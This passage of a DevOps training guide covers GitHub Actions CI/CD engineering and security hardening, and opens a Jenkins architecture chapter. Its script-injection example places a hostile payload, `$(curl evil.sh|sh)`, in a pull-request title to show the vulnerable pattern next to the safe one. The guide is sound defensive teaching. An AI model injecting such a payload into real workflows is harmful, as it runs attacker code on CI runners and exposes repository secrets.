- **Handoff to Phase 07:** Next is the flagship **CI/CD deep dive — Phase 07: GitHub Actions — Complete CI/CD Engineering** (covering all 9 subsections A–I, 8 practical projects across Java/Python/Frontend/AI/Docker/AWS/K8s/Terraform, deep security hardening, and GitHub Actions vs Jenkins!).

Next: Proceed to **Phase 07 — GitHub Actions: Complete CI/CD Engineering**.

---

<!-- SOURCE: chapters/phase_07_github_actions/01_subsection_a_fundamentals.md -->

# Phase 07 — GitHub Actions: Complete CI/CD Engineering

> **Verified Phase 07 Baseline (December 2026 — Node.js 24 & ESM Era):**  
> `actions/checkout@v7` | `actions/setup-java@v6` | `actions/setup-python@v7` | `actions/setup-node@v7` | `actions/cache@v6` | `actions/upload-artifact@v4+` | `github/codeql-action@v4` | `actions/attest-build-provenance@v4` (wraps `actions/attest`) | `docker/build-push-action@v6+` | `aws-actions/configure-aws-credentials@v4`  
> **Self-Hosted Runner Minimum:** **`>= 2.327.1`** for Node.js 24 actions!  
> **Companion Project Suite:** `projects/phase-07-github-actions/` (**8 executable CI/CD workflows + composite action + security validator**)

---

## 7.1 Subsection A — GitHub Actions Fundamentals

### A. Architecture & Execution Lifecycle

GitHub Actions is an **event-driven CI/CD orchestration engine** tightly integrated into GitHub repositories, rulesets, environments, and security scanning. Workflows live as YAML files under `.github/workflows/*.yml`.

```mermaid
flowchart LR
    EVT["Event (push, pull_request, release, schedule, dispatch)"] --> CTL["GitHub Actions Control Plane"]
    CTL --> J1["Job A (runs-on: ubuntu-latest — ephemeral VM)"]
    CTL --> J2["Job B (parallel — needs: [])"]
    J1 & J2 --> J3["Job C (needs: [A, B])"]
    J3 --> ENV["GitHub Environment Gate (approval + scoped secrets + OIDC)"]
    J1 -. "actions/upload-artifact / actions/cache@v6" .-> STG["Artifact & v2 Cache Storage"]
    STG -.-> J3
```

**Core Hierarchy:** `Event` → `Workflow` (`.yml`) → `Job` (runs on one isolated **runner** VM, parallel by default!) → `Step` (shell `run:` or reusable `uses:` **Action**) → `Artifacts` / `Cache` / `Job Outputs`.

### B. Runners: GitHub-Hosted vs. Self-Hosted

| Dimension | **GitHub-Hosted Runners** | **Self-Hosted Runners (ARC / EC2)** |
| :--- | :--- | :--- |
| **Isolation** | **Fresh ephemeral VM per job**, destroyed after | Must be **ephemeral (`--ephemeral` / Kubernetes ARC!)** — persistent runners leak secrets between jobs! |
| **VPC / GPU Access** | No private VPC or GPUs (except larger paid tiers) | **Direct private VPC/EKS & GPU access** for ML evals/internal deploys |
| **Maintenance** | Zero (GitHub patches OS & runner) | You patch OS, Docker, runner **`>= 2.327.1`**, and egress |
| **Public Repo Security** | Safe for external forks | **NEVER attach persistent self-hosted runners to public repos!** |

### C. Environment Variables, Contexts, Expressions, and Workflow Commands

- **Env precedence:** step `env:` > job `env:` > workflow `env:`.
- **Key contexts:** `github.*` (`sha`, `ref`, `actor`, `event_name`), `env.*`, `vars.*` (non-secret repo/org vars), `secrets.*`, `needs.<job>.outputs.<key>`, `steps.<id>.outputs.<key>`, `matrix.*`, `runner.os`.
- **Modern workflow commands (replace deprecated `::set-output`!):**
  ```bash
  echo "version=1.2.3" >> "$GITHUB_OUTPUT"
  echo "APP_ENV=staging" >> "$GITHUB_ENV"
  echo "### Build Summary" >> "$GITHUB_STEP_SUMMARY"
  ```
- **Artifacts vs. Cache:**
  - **Cache (`actions/cache@v6`, v2 cache API):** speeds up *re-downloadable dependencies* (`~/.m2`, `uv`, `node_modules`) — cache misses must **never** break a build!
  - **Artifacts (`actions/upload-artifact@v4+`, `v1–v3` deprecated):** passes **build outputs** (JARs, coverage XML, SBOMs, eval reports) between jobs or for audit retention (`retention-days: 14`).

---

<!-- SOURCE: chapters/phase_07_github_actions/02_subsection_b_triggers.md -->

# Phase 07 (Part 2) — Subsection B: Workflow Triggers & Security Implications

## 7.2 Complete Trigger Matrix

| Trigger | Fires When | Classic Use | Security Risk |
| :--- | :--- | :--- | :--- |
| **`push`** | Commit pushed to matching branch/tag | Build, publish image on `main`/`v*` | Low–Medium (trusted write access) |
| **`pull_request`** | PR opened/updated/reopened | CI tests, lint, plan (read-only token, **no secrets for forks!**) | Low (runs **merged PR commit** safely sandboxed) |
| **`pull_request_target`** | PR event, running **base-branch workflow** | Label PRs, comment welcome message | **CRITICAL ("pwn request")** — holds **write token & secrets**! |
| **`workflow_dispatch`** | Manual UI / API trigger with typed `inputs:` | Hotfix deploys, rollbacks, ad-hoc evals | Guard via Environment approvals |
| **`schedule`** | Cron (UTC; **not exact-to-the-second!**) | Nightly CVE scans, ML drift checks, Dependabot | Can drop during heavy load |
| **`release`** | GitHub Release published/prereleased | Publish packages, deploy prod tag | Verify Tag Ruleset protection! |
| **`workflow_call`** | Called by another workflow (reusable!) | Enterprise shared CI templates | Pin callee ref/SHA |
| **`workflow_run`** | After another workflow completes | Follow-up comment/deploy after untrusted PR CI | **High** if blindly extracting untrusted artifacts/code! |
| **`repository_dispatch`** | External webhook/API event | Cross-repo GitOps promotion | Restrict token scope & validate payload |

### The "Pwn Request" Exploit (`pull_request_target` + Checkout)

```mermaid
flowchart LR
    ATK["External Fork PR (malicious pom.xml / build script)"] --> PRT["pull_request_target (BASE token = write + SECRETS exposed!)"]
    PRT -- "UNSAFE checkout of head.sha (blocked by checkout@v7 default!)" --> RCE["Attacker code steals secrets / pushes to main!"]
    PRT -- "SAFE: actions/checkout@v7 default (refuses fork PR code!)" --> OK["Safe metadata-only check OR isolated workflow"]
```

> **2026 Security Guarantee:** `actions/checkout@v7` **refuses by default** to check out untrusted fork PR code inside `pull_request_target` or `workflow_run` unless someone explicitly adds `allow-unsafe-pr-checkout: true`—never bypass it!

### Branch, Path, Tag Filters & Conditionals

```yaml
on:
  push:
    branches: [main, "release/*"]
    tags: ["v*"]
    paths: ["services/orders/**", "pom.xml"]
    paths-ignore: ["**/*.md", "docs/**"]
```
- **Tip:** Never pair `paths:` filters with a **required Ruleset status check**, or PRs touching only `README.md` sit stuck "Expected — Waiting for status to be reported"! Instead, add a tiny summary aggregator job that always runs (`if: always()`).
- Use `if: github.event_name == 'push' && github.ref == 'refs/heads/main'` to skip publish/deploy steps on PRs.

---

<!-- SOURCE: chapters/phase_07_github_actions/03_subsection_c_advanced_engineering.md -->

# Phase 07 (Part 3) — Subsection C: Advanced Workflow Engineering

## 7.3 DAGs, Matrices, Dynamic Matrices, and Outputs

- **Parallel by default; serialize via `needs:`:** Jobs run concurrently across independent runners. Use `outputs:` to pass small strings (`version`, `image_digest`, `changed_services`) downstream:
  ```yaml
  jobs:
    detect:
      runs-on: ubuntu-latest
      outputs:
        matrix: ${{ steps.set.outputs.matrix }}
      steps:
        - id: set
          run: echo 'matrix=["order-service","catalog-service"]' >> "$GITHUB_OUTPUT"

    build:
      needs: detect
      if: ${{ needs.detect.outputs.matrix != '[]' }}
      strategy:
        fail-fast: false        # Show ALL broken services, don't cancel siblings!
        matrix:
          service: ${{ fromJSON(needs.detect.outputs.matrix) }}
      runs-on: ubuntu-latest
      steps:
        - run: echo "Building ${{ matrix.service }}"
  ```
- **Concurrency & Cancellation:**
  ```yaml
  concurrency:
    group: ${{ github.workflow }}-${{ github.ref }}
    cancel-in-progress: true    # TRUE for PR CI; FALSE for production deploys (never kill mid-terraform-apply!)
  ```

## 7.4 Reusable Workflows vs. Composite, JavaScript, and Docker Actions

| Mechanism | Purpose | Supports Secrets / Multiple Jobs? | Runs On |
| :--- | :--- | :--- | :--- |
| **Reusable Workflow (`workflow_call`)** | Standardize full multi-job pipelines across 50 repos | **Yes** (multi-job, Environments, explicit `secrets:`) | Caller's runners |
| **Composite Action (`action.yml`)** | Reuse a sequence of shell/action steps inside one job | Uses caller step env/inputs | Any OS |
| **JavaScript Action (Node 24)** | Fast cross-platform API/logic actions | Yes (via inputs) | Linux/macOS/Windows |
| **Docker Action (`Dockerfile`)** | Bundle arbitrary CLI tools cleanly | Yes (via inputs/env) | **Linux runners only** |

**Rule of Thumb:** Start with a **composite action** for shared setup steps (`setup-java` + Maven cache + auth), graduate to **`workflow_call` reusable workflows** for org-wide build/scan/deploy contracts, and write **JS/Docker actions** only when reusable logic genuinely outgrows shell scripts.

---

<!-- SOURCE: chapters/phase_07_github_actions/04_subsection_d_stack_ci.md -->

# Phase 07 (Part 4) — Subsection D: CI for Java, Python/FastAPI, React/Angular, and AI/ML

## 7.5 Four Stack-Specific CI Blueprints

| Stack | Runtime Setup Action | Key CI Stages | Critical Cache / Artifact |
| :--- | :--- | :--- | :--- |
| **Java & Spring Boot** | `actions/setup-java@v6` (`temurin`, `25`/`21`, `cache: maven`) | `./mvnw -B verify` (JUnit 6 / TestNG, Failsafe ITs, JaCoCo, SonarQube, JAR) | `~/.m2/repository`, JAR + JaCoCo XML |
| **Python & FastAPI** | `actions/setup-python@v7` (`3.13`/`3.14`) + `uv` | `uv sync --frozen`, `ruff check`, `mypy`/`pyright`, `pytest --cov`, wheel build | `uv` cache, coverage XML, `.whl` |
| **React & Angular** | `actions/setup-node@v7` (`22`/`24`, npm cache built-in; or `pnpm`) | `npm ci` / `pnpm install --frozen-lockfile`, lint, typecheck, unit tests, `build` | npm/pnpm store, `dist/` bundle |
| **AI & Machine Learning** | `actions/setup-python@v7` + `uv` | Data schema validation, unit tests, **eval-set threshold gate**, MLflow tracking URI, model artifact hash | Model card + eval metrics JSON (`upload-artifact`) |

> **Remember `setup-node@v7` Breaking Change:** Legacy `NODE_AUTH_TOKEN` implicit fallback was removed—pass registry tokens explicitly if publishing private npm packages!

> **AI CI Cost & Determinism Rule:** Never run full GPU fine-tuning or expensive live LLM calls on every PR commit! Use **mocked/cached VCR fixtures** + **small golden evaluation slices** on PRs, and schedule heavy live eval/MLflow runs nightly (`schedule`) or on release tags (`release`).

---

<!-- SOURCE: chapters/phase_07_github_actions/05_subsection_e_docker.md -->

# Phase 07 (Part 5) — Subsection E: GitHub Actions and Docker

## 7.6 Container Supply-Chain Pipeline (Buildx → Scan → SBOM → Sign → Attest)

```mermaid
flowchart LR
    SRC["Source + Dockerfile (multi-stage)"] --> BX["Buildx + BuildKit (type=gha cache, amd64/arm64)"]
    BX --> TRV["Trivy Image Scan (CRITICAL/HIGH gate)"]
    TRV --> SBOM["Syft / BuildKit SBOM (SPDX / CycloneDX)"]
    SBOM --> PUSH["Push by Immutable Digest (GHCR / ECR / Docker Hub)"]
    PUSH --> SIGN["Cosign Keyless Sign (OIDC) + actions/attest-build-provenance@v4"]
```

- **BuildKit + GHA Cache:** `cache-from: type=gha` and `cache-to: type=gha,mode=max` cuts rebuilds from 5 minutes to ~30 seconds!
- **Tagging Strategy:** **Never deploy `:latest`!** Tag immutably with `sha-<short>` and SemVer `vX.Y.Z` (`docker/metadata-action`) and reference **by `@sha256:...` digest** in Kubernetes/Argo CD (Phases 12–13)!
- **Multi-platform:** `platforms: linux/amd64,linux/arm64` supports AWS Graviton (`arm64` = ~20% cheaper compute!).
- **Registry Auth:**
  - **GHCR (`ghcr.io`):** uses `GITHUB_TOKEN` with `packages: write` (zero extra secrets!).
  - **AWS ECR:** uses **OIDC** + `aws-actions/amazon-ecr-login` (zero static IAM keys!).
  - **Docker Hub:** scoped PAT in secret (avoid account-wide password).
- **Signing & SBOM:** Generate SPDX/CycloneDX SBOM (`provenance: true, sbom: true` in `docker/build-push-action`), sign keyless via **Sigstore Cosign** (Fulcio/Rekor using GitHub OIDC!), and attach SLSA provenance via **`actions/attest-build-provenance@v4`** (wrapping `actions/attest`!).

---

<!-- SOURCE: chapters/phase_07_github_actions/06_subsection_f_g_aws_k8s.md -->

# Phase 07 (Part 6) — Subsections F & G: GitHub Actions with AWS and Kubernetes

## 7.7 Subsection F — AWS OIDC Federation (Zero Long-Lived Keys!)

**Never store `AWS_ACCESS_KEY_ID` + `AWS_SECRET_ACCESS_KEY` in GitHub Secrets!** Static keys leak, never expire, and have broad blast radius. Instead, configure **OpenID Connect (OIDC)** between GitHub and AWS IAM:

```mermaid
sequenceDiagram
    participant GHA as GitHub Actions Runner
    participant OIDC as GitHub OIDC Provider
    participant STS as AWS STS (AssumeRoleWithWebIdentity)
    participant AWS as AWS (ECR / S3 / ECS / EKS / Terraform)

    GHA->>OIDC: Request signed JWT (permissions: id-token: write)
    OIDC-->>GHA: Short-lived JWT (sub=repo:org/repo:environment:prod)
    GHA->>STS: Exchange JWT for temporary STS creds (15-60m TTL)
    STS->>STS: Verify IAM Trust Policy matches exact repo + branch/env!
    STS-->>GHA: Temp AccessKeyId + SecretAccessKey + SessionToken
    GHA->>AWS: Deploy ECR / S3 / ECS / EKS / Terraform
```
**Critical IAM Trust Policy Condition:** Always restrict `token.actions.githubusercontent.com:sub` to the exact repo **and** branch/environment (e.g., `repo:rohitlavate97/devops-guide:environment:prod`), **never** `repo:org/*`!

**AWS Target Integration Patterns:**
- **S3 / CloudFront (React/Angular):** `aws s3 sync dist/ s3://... --delete` + CloudFront invalidation.
- **EC2:** SSM Send-Command (`aws ssm send-command`) — zero inbound SSH port 22!
- **ECR + ECS:** Build/push image → render task definition with immutable digest → `aws ecs update-service --force-new-deployment` + `wait services-stable`.
- **EKS:** `aws eks update-kubeconfig --name <cluster>` → `helm upgrade --install --atomic` (details in Phase 12).
- **Terraform:** `plan` on PR (comment diff, read-only role!), `apply` on `main` (write role scoped via GitHub Environment approval!).

## 7.8 Subsection G — GitHub Actions & Kubernetes / GitOps

- **Auth:** Short-lived OIDC tokens (`aws eks update-kubeconfig` or kubeconfig **never** committed!).
- **Validate BEFORE deploy:** `helm lint`, `helm template | kubeconform -strict`, `kubectl apply --dry-run=server`.
- **Rollout safety:** `helm upgrade --install --atomic --timeout 5m` or `kubectl rollout status deployment/order-service --timeout=180s` (auto-rollback on failed readiness probes!).
- **Modern Best Practice (Push vs. Pull GitOps — Phase 13):** Instead of giving CI direct cluster-admin write access to prod EKS, have GitHub Actions **commit the new image digest into a GitOps manifest repo** and let **Argo CD** reconcile inside the cluster!

---

<!-- SOURCE: chapters/phase_07_github_actions/07_subsection_h_security.md -->

# Phase 07 (Part 7) — Subsection H: GitHub Actions Security Hardening

## 7.9 Enterprise Security Checklist (Every Control Explained)

1. **Least-Privilege `GITHUB_TOKEN`:** Set workflow-level `permissions: {}` or `permissions: contents: read`, and elevate *only* on the specific job needing `packages: write`, `id-token: write`, or `security-events: write`.
2. **Three Secret Tiers:** **Repository** (lowest scope) < **Organization** (shared allow-listed repos) < **Environment** (`prod` secrets released *only* after manual reviewer approval + branch restriction!). Prefer **OIDC** over static cloud keys!
3. **Secret Masking Pitfall:** GitHub masks exact secret strings—**it does NOT mask base64/JSON-escaped transforms** (`echo "$SECRET" | base64` prints plaintext!). Never echo secrets.
4. **Script Injection Prevention (CRITICAL!):** **NEVER** interpolate untrusted `${{ github.event.pull_request.title }}`, branch names, or commit messages directly inside `run:`:
   ```yaml
   # VULNERABLE — attacker PR title `$(curl evil.sh|sh)` executes!
   # run: echo "${{ github.event.pull_request.title }}"

   # SAFE — pass through environment variable!
   env:
     PR_TITLE: ${{ github.event.pull_request.title }}
   run: printf '%s\n' "$PR_TITLE"
   ```
5. **SHA-Pin Third-Party Actions:** Mutable tags (`@v4`, `@main`) can be hijacked (as seen in real-world supply-chain compromises!). Pin external actions to their **40-char commit SHA** with a version comment (`uses: third-party/action@<40-hex-sha> # v4.1.0`) and let **Dependabot** update SHAs weekly!
6. **CodeQL (`github/codeql-action@v4`, Node 24):** Automated semantic SAST scanning on PRs & weekly schedule.
7. **Dependabot & Dependency Review (`actions/dependency-review-action`):** Fail PRs introducing new `HIGH`/`CRITICAL` CVEs or banned copyleft licenses before merge!
8. **Artifact Attestations (`actions/attest-build-provenance@v4` / `actions/attest`):** Cryptographically prove a binary/container came from *this* repo, commit, and workflow—verifiable at runtime/admission (Phase 15!).
9. **Hardened Self-Hosted Runners:** Ephemeral VMs/Kubernetes ARC pods, private repos only, restricted egress firewall, non-root execution, runner version `>= 2.327.1`, separate runner pools for untrusted PRs vs. prod deploys!

---

<!-- SOURCE: chapters/phase_07_github_actions/08_subsection_i_gha_vs_jenkins.md -->

# Phase 07 (Part 8) — Subsection I: GitHub Actions vs. Jenkins

## 7.10 Eleven-Dimension Enterprise Comparison

| Dimension | **GitHub Actions** | **Jenkins (Phase 08)** |
| :--- | :--- | :--- |
| **Architecture** | Managed SaaS event-driven control plane + ephemeral runners | Self-hosted Java controller + distributed agents |
| **Runner / Agent Mgmt** | Zero ops (hosted); K8s ARC for self-hosted | You patch/upgrade controller, Java, plugins, agents, HA |
| **Scalability** | Elastic burst horizontally in seconds | Scales well with K8s/EC2 agent plugins; controller can bottleneck |
| **Security Model** | Native OIDC, Environments, Rulesets, Push Protection, `GITHUB_TOKEN` | Requires careful RBAC, Vault/Creds plugin, agent isolation, plugin CVE patching |
| **Reusability** | Marketplace Actions + `workflow_call` + Composite Actions | 1,800+ plugins + Groovy Shared Libraries (powerful, fragile upgrades!) |
| **Maintenance Burden** | **Very low** | **High** (plugin dependency hell!) |
| **Cost Model** | Free tier + per-minute billing (private repos; watch heavy monorepos!) | Compute-only infra cost + **engineer ops labor** (often dominates!) |
| **Enterprise Adoption** | Default for new cloud-native/GitHub teams | Deeply entrenched in banks, legacy on-prem, air-gapped fleets |
| **Cloud Integration** | First-class OIDC to AWS/Azure/GCP | Good via plugins / IAM instance roles |
| **Kubernetes Integration** | Excellent (`helm`, Argo CD, ARC runners) | Strong (Jenkins Kubernetes plugin ephemeral pod agents) |
| **Best Use Cases** | GitHub-hosted code, OSS, SaaS, fast OIDC/Docker/K8s CI/CD | Complex custom Groovy pipelines, non-GitHub VCS, air-gapped on-prem, legacy enterprise migrations |

## When to Choose Which — Or Both Together!

- **Choose GitHub Actions** when your source lives on GitHub and you want minimal platform maintenance, native PR/Ruleset/CodeQL/OIDC integration, and modern reusable YAML.
- **Choose Jenkins** when compliance mandates fully air-gapped self-hosted orchestration, non-GitHub VCS (Bitbucket Server/Perforce), or massive existing Groovy Shared Library investments.
- **Hybrid ("Both Together"):** Common in enterprises migrating gradually—keep **GitHub Actions** for fast PR CI, linting, CodeQL, Docker builds, and security gates, while triggering legacy **Jenkins** jobs via webhook/API strictly for mainframe/on-prem release steps until retired!

---

<!-- SOURCE: chapters/phase_07_github_actions/09_projects_01_to_08_guide.md -->

# Phase 07 (Part 9) — All 8 Practical Projects Guide (`projects/phase-07-github-actions/`)

## 7.11 Portfolio Matrix (All 8 Required Projects)

| # | Workflow File | Stack / Capability | Security & Reliability Highlights |
| :---: | :--- | :--- | :--- |
| **1** | `workflows/01-java-spring-ci.yml` | Maven 3.9, JDK 21, `setup-java@v6`, JaCoCo artifact, **CodeQL `v4`** | Separate `security-events: write` only on `codeql` job; `cancel-in-progress: true` |
| **2** | `workflows/02-fullstack-ci.yml` | Parallel **Java 25** + **Python 3.13** + **Node 24** (`setup-node@v7`) | `gate-summary` (`if: always()`) avoids stuck path-filtered Ruleset checks! |
| **3** | `workflows/03-docker-publish-sign.yml` | Buildx + BuildKit GHA cache + multi-arch `amd64`/`arm64` + GHCR + SBOM | Immutable `sha-`/SemVer tags, **`actions/attest-build-provenance@v4`**, `cancel-in-progress: false` |
| **4** | `workflows/04-aws-oidc-deploy.yml` | AWS **OIDC** (`configure-aws-credentials@v4`) → ECS rolling wait | Zero static IAM keys! Scoped via GitHub Environment (`staging`/`prod`) |
| **5** | `workflows/05-k8s-helm-deploy.yml` | EKS kubeconfig via OIDC → `helm lint` → `helm upgrade --atomic` | Auto-rollback on failed probes; immutable `sha256` digest input |
| **6** | `workflows/06-terraform-cicd.yml` | `fmt`/`init`/`validate` PR check → `apply` on `main` | `production` Environment approval gate; `cancel-in-progress: false` |
| **7** | `workflows/07-ai-ml-ci.yml` | `setup-python@v7` + `cache@v6` (`uv`) + data/eval threshold + MLflow hook | Nightly `schedule` + path-filtered PR eval slice (controls GPU/API cost!) |
| **8** | `workflows/08-enterprise-multi-env.yml` | `release: published` → `dev` → `staging` → `production` | Uses reusable Composite Action; **zero rebuild** between environments! |

### Enterprise Promotion Flow (Project 08)

```mermaid
flowchart LR
    REL["Signed Release Tag vX.Y.Z"] --> DEV["deploy-dev (composite action)"]
    DEV --> STG["deploy-staging (smoke & contract tests)"]
    STG --> GATE["Environment Approval Gate (production + branch rule)"]
    GATE --> PROD["deploy-prod (exact same immutable digest!)"]
```

### Verification & Testing Notes
- Static linter (`scripts/validate_workflows.py`) checks least-privilege `permissions:`, `concurrency:`, zero `::set-output`, zero static `AWS_SECRET_ACCESS_KEY`, `actions/checkout@v7`+, `pull_request_target` fork safety, and **blocks `${{ github.event.* }}` script injection inside `run:`**!
- Live execution of Docker/AWS/EKS/Terraform/CodeQL workflows requires a GitHub repository, OIDC IAM roles, and target clusters (built in **Phases 09–13**). Always replace `@vX` tags with 40-char commit SHAs in regulated production repos!

---

<!-- SOURCE: chapters/phase_07_github_actions/10_exercises_and_interviews.md -->

# Phase 07 (Part 10) — Practical Exercises and Interview Preparation

## 7.12 Hands-On Exercises (Section H)
- **Beginner:** (1) Write a 2-job workflow passing a version string via `$GITHUB_OUTPUT` + `needs.<job>.outputs`; (2) compare `actions/cache@v6` vs `actions/upload-artifact@v4`; (3) add a Markdown table to `$GITHUB_STEP_SUMMARY`; (4) fix a deprecated `::set-output` snippet.
- **Intermediate:** (5) Convert Project 01 into a **reusable workflow (`workflow_call`)** called by two repos; (6) build a **dynamic matrix** detecting only changed services in `services/*`; (7) configure `concurrency:` safely (`cancel-in-progress: true` for PR vs `false` for Terraform apply); (8) add a negative test in `validate_workflows.py` catching `pull_request_target` + `allow-unsafe-pr-checkout: true`.
- **Advanced:** (9) Wire real **GitHub OIDC → AWS IAM Role** restricting `sub` to `repo:org/repo:environment:prod` and confirm `aws sts get-caller-identity` with zero static keys; (10) publish a multi-arch `amd64/arm64` image to GHCR with **SBOM + `actions/attest-build-provenance@v4`** and verify via `gh attestation verify`; (11) run **actionlint** + Dependabot SHA pinning; (12) architect an ephemeral **ARC (Actions Runner Controller)** self-hosted runner pool inside Kubernetes with isolated egress!

## 7.13 Interview Preparation (Section I)
1. **Why is `pull_request_target` dangerous?** Runs base-branch workflow with **write `GITHUB_TOKEN` + repo secrets** even for external fork PRs. Checking out untrusted fork code enables immediate RCE & secret theft (**"pwn request"**). `actions/checkout@v7` blocks that by default!
2. **How do you stop script injection in `run:` steps?** Never interpolate `${{ github.event.pull_request.title }}` directly inside `run:`—bind it to an `env:` variable and quote `"$PR_TITLE"` in shell.
3. **Why use AWS OIDC instead of `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`?** Short-lived JWT exchanged via STS (`AssumeRoleWithWebIdentity`, 15–60m TTL), zero static secrets to leak/rotate, fine-grained IAM trust scoped to exact `repo` + `environment`.
4. **Why pin third-party actions to a 40-char commit SHA?** Branch/major tags (`@v4`) are mutable and can be force-pushed after maintainer account compromise; SHAs are immutable content hashes (updated cleanly via Dependabot).
5. **Artifacts vs. Cache?** Cache (`actions/cache@v6`) accelerates *re-downloadable deps* (miss must be non-fatal); Artifacts (`upload-artifact@v4+`) transfer *built outputs/reports* across jobs or retention windows.
6. **Why set `cancel-in-progress: false` for Terraform/deploys?** Killing a runner mid-`terraform apply` leaves locked state and half-created cloud resources; queue deploys sequentially instead!
7. **GitHub Actions vs. Jenkins?** GHA wins for GitHub-hosted cloud-native orgs (zero control-plane maintenance, native OIDC/Rulesets/CodeQL); Jenkins fits air-gapped on-prem, non-GitHub VCS, or heavy legacy Groovy investments. Hybrid setups use GHA for PR CI and Jenkins strictly for legacy releases.
8. **Why do path filters break required Ruleset checks?** Skipping the workflow leaves the required check permanently pending on doc-only PRs. Use a lightweight always-running summary job (`if: always()`)!
9. **Self-hosted runner #1 rule?** Ephemeral single-job VMs/ARC pods only, private repos only, runner `>= 2.327.1` for Node 24 actions, zero shared caches between untrusted PRs and prod deploys.
10. **What does `actions/attest-build-provenance@v4` produce?** Cryptographically signed SLSA build provenance attestations binding an image/artifact digest to the exact repo, commit SHA, and workflow—verifiable before production admission (Phase 15!).

---

<!-- SOURCE: chapters/phase_07_github_actions/11_phase07_summary_and_references.md -->

# Phase 07 Summary, Checkpoints, and Handoff to Phase 08

- **All 9 subsections (A–I) & all 8 practical workflows completed** (`actions/checkout@v7`, `setup-java@v6`, `setup-python@v7`, `setup-node@v7`, `cache@v6`, `codeql-action@v4`, `attest-build-provenance@v4`, AWS OIDC, Helm atomic, Terraform, AI/ML CI, enterprise multi-env, GHA vs Jenkins 11-dimension comparison).
- **Project Suite:** `projects/phase-07-github-actions/` (8 workflows + composite action + security linter + negative injection tests).
- **Handoff to Phase 08:** **Phase 08 — Jenkins and Enterprise CI/CD Engineering** covers self-hosted controller/agent architecture, Declarative & Scripted `Jenkinsfile`, Shared Libraries, credentials, distributed Docker/Kubernetes agents, and enterprise microservice pipelines!

Next: Proceed to **Phase 08 — Jenkins and Enterprise CI/CD Engineering**.

---

<!-- SOURCE: chapters/phase_08_jenkins/01_part1_architecture_pipelines.md -->

# Phase 08 — Jenkins and Enterprise CI/CD Engineering

> **Verified Phase 08 Baseline (December 2026):**  
> **Jenkins LTS:** **`2.580.3`** (Nov 25, 2026) — **requires OpenJDK 21 or OpenJDK 25** (Java 17 reached EOL on Jenkins LTS after `2.541.x` under Jenkins' 2+2+2 Java support policy).  
> **Ecosystem:** **JCasC** (Configuration as Code), **Kubernetes Plugin** (ephemeral pod agents), **Shared Libraries** (`vars/*.groovy`), **Trivy** `v0.77.0`  
> **Companion Project:** `projects/phase-08-jenkins-enterprise/` — *Enterprise Jenkins Pipeline for Spring Boot Microservices*

---

## 8.1 Fundamentals & Enterprise Architecture: Controller and Distributed Agents

### A. Why Jenkins Still Exists in Large Enterprises

Despite **GitHub Actions** dominating greenfield cloud-native teams (Phase 07), **Jenkins** remains entrenched across banks, telecoms, defense contractors, and large Java enterprises running on-premises or private-VPC SCM servers, custom compliance gates, legacy Maven monoliths, and decade-old shared libraries. Understanding Jenkins internals lets you operate, harden, and—where justified—migrate enterprise CI/CD safely without disrupting hundreds of developers.

### B. Internal Architecture: Controller, Queue, Executors & Remoting

Jenkins separates **orchestration state** from **untrusted build execution**:

1. **Controller (formerly "master"):** Runs inside a single JVM process (OpenJDK 21/25), hosts the web UI, REST API, webhook listener (`/github-webhook/`), build scheduler, RBAC authorization engine, encrypted secret store (`credentials.xml` encrypted by `secrets/master.key` and `hudson.util.Secret`), and XML job configuration under `JENKINS_HOME`.
2. **Distributed Agents (formerly "slaves"):** Isolated VMs, containers, or ephemeral Kubernetes pods communicating via **inbound WebSocket** (preferred behind NAT/firewalls — no exposed inbound TCP `50000` port required!) or outbound SSH (`agent-jar`).
3. **CPS Execution Engine (Pipeline Continuation-Passing Style):** Declarative and Scripted `Jenkinsfile`s execute Groovy transformed via CPS so pipeline state serializes to disk (`program.dat`) across controller restarts—which also means non-serializable Java objects inside Groovy loops throw `NotSerializableException` unless marked `@NonCPS`.

```mermaid
flowchart TB
    GH["GitHub / GitLab Webhook (HMAC-SHA256 Verified)"] --> CTL["Jenkins 2.580.3 Controller (numExecutors: 0, JCasC, JDK 21/25)"]
    CTL -- "Kubernetes Plugin (ephemeral pod per build)" --> A1["Pod Agent: maven (JDK 21/25 + cached .m2)"]
    CTL -- "Sidecar Container" --> A2["Pod Agent: trivy / rootless BuildKit"]
    CTL -- "Scoped Lookup Only" --> VLT["Vault / OpenBao / Credentials Store"]
    A1 --> ART["Artifact Registry (Nexus / Artifactory / ECR)"]
    A2 --> ART
    CTL --> OBS["Prometheus /metrics + Audit Logs"]
```

> [!WARNING]
> **Enterprise Rule #1 — Set `numExecutors: 0` on the Controller:** Never run application builds on the Jenkins controller. Any untrusted `sh` step or compromised Maven plugin executing on the controller can read `$JENKINS_HOME/secrets/master.key` and decrypt **every** production credential across the entire organization.

### C. Installation & Immutable Controller Setup (JCasC)

Manual click-ops configuration causes undocumented snowflake controllers that take days to rebuild after a disk failure. Production teams run a **pinned container image** with **baked plugins (`plugins.txt`)** and **JCasC (`casc/jenkins.yaml`)**:

- **Controller image:** `jenkins/jenkins:2.580.3-lts-jdk21` (or `-jdk25` after validating plugin compatibility).
- **Plugin pinning:** Install plugins via `jenkins-plugin-cli --plugin-file plugins.txt` at image build time rather than clicking "Update All" in production.
- **Persistent storage:** Mount `$JENKINS_HOME` onto encrypted backed-up storage (EBS `gp3` or EFS only for low-IOPS metadata — **never** run busy workspace builds on NFS/EFS!).
- **No `pollSCM`:** Always push events via HMAC-verified webhooks (`/github-webhook/`). Cron polling wastes controller threads and delays feedback.

## 8.2 Declarative vs. Scripted Pipelines & Core Engineering

| Dimension | **Declarative Pipeline** (`pipeline { ... }`) | **Scripted Pipeline** (`node { ... }`) |
| :--- | :--- | :--- |
| **Syntax & Validation** | Strict schema (`agent`, `options`, `stages`, `post`, `when`); pre-validated before execution | Arbitrary Groovy (`try/catch/finally`, custom loops, closures) |
| **Blue Ocean / Stage View** | Clean structured stage graph and `post` conditions | Free-form stages; harder to standardize across 50 repos |
| **Error Handling & Retries** | Declarative `retry(3)`, `timeout(...)`, `post { always/failure/cleanup }` | Full programmatic control |
| **Recommended Enterprise Role** | **90%+ of application `Jenkinsfile`s** | Internal reusable steps inside **`vars/*.groovy`** Shared Libraries |

### Essential Declarative Guardrails

1. **`options { disableConcurrentBuilds(); timeout(time: 30, unit: 'MINUTES'); timestamps() }`** — prevents wedged builds from tying up agents indefinitely and caps log retention (`buildDiscarder(logRotator(numToKeepStr: '30', artifactNumToKeepStr: '10'))`).
2. **`parallel { ... }`:** Execute independent verification checks (**SonarQube**, **Trivy FS**, **Checkov**, **OWASP**) concurrently inside one pod agent with multi-container sidecars (`container('trivy')`). Add `failFast true` when fast developer feedback outweighs collecting all reports.
